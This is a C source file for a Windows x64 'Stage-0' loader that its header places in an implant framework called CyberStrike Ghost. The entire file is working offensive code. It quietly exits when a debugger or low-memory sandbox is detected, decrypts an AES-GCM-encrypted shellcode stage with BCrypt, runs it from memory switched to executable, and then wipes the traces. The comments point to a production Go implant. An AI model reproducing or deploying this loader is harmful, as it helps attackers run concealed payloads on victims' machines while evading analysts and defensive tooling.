/*
 * CyberStrike Ghost Stage-0 native loader (Windows x64, C + WinAPI/BCrypt).
 *
 * Lab prototype of the native bootstrap layer:
 *   1. environment gate (debugger/remote-debugger checks; silent exit)
 *   2. AES-256-GCM decrypt of an encrypted PIC Stage-1 blob using BCrypt
 *   3. W^X memory transition (RW -> RX, never RWX) + call + wipe
 *
 * Build (lab): ./scripts/build-ghost-stage0.sh
 * Usage: stage0.exe <sealed-blob> <key-hex>
 * The production Go Ghost profile adds its own pre-flight gate and sleep
 * hygiene in implant/workhorse/profile_ghost*.go.
 */
#include <windows.h>
#include <bcrypt.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define STAGE0_AAD "cyberstrike:stage1"
#define STAGE0_NONCE 12
#define STAGE0_TAG 16

static int hex_nibble(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

static int parse_hex(const char *hex, unsigned char *out, size_t out_len) {
    if (!hex || strlen(hex) != out_len * 2) return 0;
    for (size_t i = 0; i < out_len; i++) {
        int hi = hex_nibble(hex[i * 2]);
        int lo = hex_nibble(hex[i * 2 + 1]);
        if (hi < 0 || lo < 0) return 0;
        out[i] = (unsigned char)((hi << 4) | lo);
    }
    return 1;
}

static int environment_gate(void) {
    if (IsDebuggerPresent()) return 0;
    BOOL remote = FALSE;
    if (CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote) && remote) return 0;
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors == 0) return 0;
    MEMORYSTATUSEX ms;
    ms.dwLength = sizeof(ms);
    if (GlobalMemoryStatusEx(&ms) && ms.ullTotalPhys < (128ULL << 20)) return 0;
    return 1;
}

static int load_file(const char *path, unsigned char **data, DWORD *size) {
    FILE *f = fopen(path, "rb");
    if (!f) return 0;
    if (fseek(f, 0, SEEK_END) != 0) { fclose(f); return 0; }
    long n = ftell(f);
    if (n <= (long)(STAGE0_NONCE + STAGE0_TAG) || n > (64 << 20)) { fclose(f); return 0; }
    rewind(f);
    unsigned char *buf = (unsigned char *)malloc((size_t)n);
    if (!buf) { fclose(f); return 0; }
    if (fread(buf, 1, (size_t)n, f) != (size_t)n) { free(buf); fclose(f); return 0; }
    fclose(f);
    *data = buf;
    *size = (DWORD)n;
    return 1;
}

static int decrypt_aes_gcm(const unsigned char *key, const unsigned char *blob, DWORD blob_len,
                           unsigned char **plain, DWORD *plain_len) {
    if (blob_len <= STAGE0_NONCE + STAGE0_TAG) return 0;
    const unsigned char *nonce = blob;
    const unsigned char *tag = blob + STAGE0_NONCE;
    const unsigned char *ct = blob + STAGE0_NONCE + STAGE0_TAG;
    ULONG ct_len = blob_len - STAGE0_NONCE - STAGE0_TAG;

    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE hkey = NULL;
    int ok = 0;
    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0))) goto done;
    if (!BCRYPT_SUCCESS(BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
            (PUCHAR)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0))) goto done;
    if (!BCRYPT_SUCCESS(BCryptGenerateSymmetricKey(alg, &hkey, NULL, 0,
            (PUCHAR)key, 32, 0))) goto done;
    unsigned char *out = (unsigned char *)malloc(ct_len ? ct_len : 1);
    if (!out) goto done;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
    BCRYPT_INIT_AUTH_MODE_INFO(info);
    info.pbNonce = (PUCHAR)nonce;
    info.cbNonce = STAGE0_NONCE;
    info.pbTag = (PUCHAR)tag;
    info.cbTag = STAGE0_TAG;
    info.pbAuthData = (PUCHAR)STAGE0_AAD;
    info.cbAuthData = (ULONG)strlen(STAGE0_AAD);
    ULONG got = 0;
    NTSTATUS st = BCryptDecrypt(hkey, (PUCHAR)ct, ct_len, &info, NULL, 0, out, ct_len, &got, 0);
    if (!BCRYPT_SUCCESS(st)) { free(out); goto done; }
    *plain = out;
    *plain_len = (DWORD)got;
    ok = 1;
done:
    if (hkey) BCryptDestroyKey(hkey);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

int main(int argc, char **argv) {
    if (!environment_gate()) {
        /* Silent benign exit when analysis/debugger signs are present. */
        return 0;
    }
    if (argc != 3) {
        fprintf(stderr, "usage: %s <sealed-blob> <key-hex>\n", argv[0]);
        return 2;
    }
    unsigned char key[32];
    if (!parse_hex(argv[2], key, sizeof(key))) {
        fprintf(stderr, "stage0: bad key hex\n");
        return 2;
    }
    unsigned char *blob = NULL;
    DWORD blob_len = 0;
    if (!load_file(argv[1], &blob, &blob_len)) {
        fprintf(stderr, "stage0: cannot read sealed blob\n");
        return 1;
    }
    unsigned char *plain = NULL;
    DWORD plain_len = 0;
    int ok = decrypt_aes_gcm(key, blob, blob_len, &plain, &plain_len);
    SecureZeroMemory(key, sizeof(key));
    SecureZeroMemory(blob, blob_len);
    free(blob);
    if (!ok || plain_len == 0) {
        fprintf(stderr, "stage0: decrypt/authentication failed\n");
        return 1;
    }
    void *mem = VirtualAlloc(NULL, plain_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mem) {
        SecureZeroMemory(plain, plain_len);
        free(plain);
        return 1;
    }
    memcpy(mem, plain, plain_len);
    SecureZeroMemory(plain, plain_len);
    free(plain);
    DWORD old = 0;
    if (!VirtualProtect(mem, plain_len, PAGE_EXECUTE_READ, &old)) {
        SecureZeroMemory(mem, plain_len);
        VirtualFree(mem, 0, MEM_RELEASE);
        return 1;
    }
    typedef int (*stage1_entry_t)(void);
    int rc = ((stage1_entry_t)mem)();
    VirtualProtect(mem, plain_len, PAGE_READWRITE, &old);
    SecureZeroMemory(mem, plain_len);
    VirtualFree(mem, 0, MEM_RELEASE);
    return rc;
}
